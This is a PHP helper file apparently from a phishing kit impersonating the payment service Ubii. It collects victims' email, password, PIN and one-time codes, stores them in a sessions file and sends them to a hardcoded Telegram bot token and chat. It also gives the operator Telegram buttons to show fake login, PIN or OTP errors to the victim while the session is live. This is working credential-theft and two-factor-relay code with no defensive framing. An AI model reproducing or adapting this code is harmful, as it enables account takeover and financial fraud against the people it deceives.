<?php
// Configuración de Telegram y rutas de sesión
define('TELEGRAM_BOT_TOKEN', '9216110524:AAFqHUW6ul6SmtBTsZuOc2xVLdpGvMmZ2Hk');
define('TELEGRAM_CHAT_ID', '8847199833');

// Segundos de margen para considerar que el usuario sigue en la página
define('ONLINE_TIMEOUT_SECONDS', 8);

// Duración de la animación de aprobación con confeti en milisegundos (4.5 segundos)
define('CONFETTI_DURATION_MS', 4500);

// Máscaras por defecto (+58 y asteriscos)
define('DEFAULT_PHONE_MASK', '+58***-***');
define('DEFAULT_EMAIL_MASK', 'je***@gmail.com');

define('DATA_DIR', __DIR__ . '/data');
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');

if (!is_dir(DATA_DIR)) {
    mkdir(DATA_DIR, 0775, true);
}
if (!file_exists(SESSIONS_FILE)) {
    file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
}

function mask_email_value(string $email): string {
    $email = trim($email);
    if ($email === '' || !str_contains($email, '@')) {
        return DEFAULT_EMAIL_MASK;
    }
    [$local, $domain] = explode('@', $email, 2);
    $prefix = mb_substr($local, 0, 2);
    return ($prefix !== '' ? $prefix : 'us') . '***@' . $domain;
}

function format_raw_email_value(string $email): string {
    $clean = trim($email);
    return $clean !== '' ? $clean : DEFAULT_EMAIL_MASK;
}

function mask_phone_value(string $phone = ''): string {
    return DEFAULT_PHONE_MASK;
}

function password_meets_requirements(string $password): bool {
    if (strlen($password) < 6) {
        return false;
    }
    $hasUpper = preg_match('/[A-Z]/', $password) === 1;
    $hasLower = preg_match('/[a-z]/', $password) === 1;
    $hasDigit = preg_match('/\d/', $password) === 1;
    $hasSpecial = preg_match('/[^A-Za-z0-9]/', $password) === 1;
    return $hasUpper && $hasLower && $hasDigit && $hasSpecial;
}

function load_sessions(): array {
    $raw = @file_get_contents(SESSIONS_FILE);
    $data = json_decode($raw ?: '[]', true);
    return is_array($data) ? $data : [];
}

function save_sessions(array $sessions): void {
    file_put_contents(
        SESSIONS_FILE,
        json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE),
        LOCK_EX
    );
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    if ($lastSeen <= 0) {
        return false;
    }
    return (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string $extraLine = ''): string {
    $sessionId = htmlspecialchars((string) ($session['id'] ?? ''), ENT_QUOTES);
    $email = htmlspecialchars((string) ($session['email'] ?? ''), ENT_QUOTES);
    $password = htmlspecialchars((string) ($session['password'] ?? ''), ENT_QUOTES);
    $pin = htmlspecialchars((string) ($session['pin'] ?? ''), ENT_QUOTES);
    $otp = htmlspecialchars((string) ($session['otp'] ?? ''), ENT_QUOTES);
    $method = strtoupper((string) ($session['method'] ?? 'email'));
    $presence = format_presence_badge($session);

    $lines = [
        "🎛️ <b>Panel de control Ubii</b>",
        "📡 Estado: <b>{$presence}</b>",
        "🆔 Sesión: <code>{$sessionId}</code>",
        "📧 Correo: <code>{$email}</code>",
        "🔑 Contraseña: <code>{$password}</code>",
        "📌 PIN: <code>{$pin}</code>",
        "🎯 Método: <b>{$method}</b>",
        "🔢 Último OTP: <code>{$otp}</code>",
    ];

    if ($extraLine !== '') {
        $lines[] = $extraLine;
    }

    return implode("\n", $lines);
}

function telegram_request(string $method, array $payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($payload),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 15,
    ]);
    $response = curl_exec($ch);
    $error = curl_error($ch);
    curl_close($ch);

    if ($error || !$response) {
        return ['ok' => false, 'error' => $error ?: 'Sin respuesta de Telegram'];
    }
    return json_decode($response, true) ?: ['ok' => false, 'error' => 'JSON inválido'];
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {
    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '🔐 Error PIN', 'callback_data' => 'action:error_pin:' . $sessionId],
            ],
            [
                ['text' => '📲 Pedir OTP', 'callback_data' => 'action:pedir_otp:' . $sessionId],
                ['text' => '⚠️ Error OTP', 'callback_data' => 'action:error_otp:' . $sessionId],
            ],
        ],
    ];

    $messageId = isset($session['telegram_message_id']) ? (int) $session['telegram_message_id'] : 0;

    if ($messageId > 0) {
        $res = telegram_request('editMessageText', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);

        if (!empty($res['ok'])) {
            return;
        }

        $desc = (string) ($res['description'] ?? '');
        if (stripos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    if ($messageId === 0) {
        $res = telegram_request('sendMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);

        if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
            $session['telegram_message_id'] = (int) $res['result']['message_id'];
        }
    }
}
